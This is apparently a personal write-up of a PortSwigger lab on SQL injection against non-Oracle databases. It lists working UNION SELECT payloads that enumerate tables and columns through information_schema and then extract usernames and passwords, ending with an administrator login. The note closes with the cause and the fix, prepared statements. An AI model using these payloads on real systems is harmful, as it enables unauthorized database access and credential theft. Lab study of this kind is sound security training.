# PortSwigger SQLi Lab — Listing Database Contents (Non-Oracle)

- **Lab:** SQL injection attack, listing the database contents on non-Oracle databases
- **Columns:** 2 columns, both text
- **Table enumeration:** `'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--`
  - Found randomized users table: `users_bfvcfn`
- **Column enumeration:** `'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_bfvcfn'--`
  - Found columns: `email`, `password_nbtzmo`, `username_rxnyjt`
- **Data extraction:** `'+UNION+SELECT+username_rxnyjt,password_nbtzmo+FROM+users_bfvcfn--`
  - Extracted `administrator` password and logged in
- **Why it works:** `information_schema` stores metadata (table/column names) for MySQL/PostgreSQL/MSSQL. Randomized names require enumeration first.
- **Fix:** Parameterized queries / prepared statements
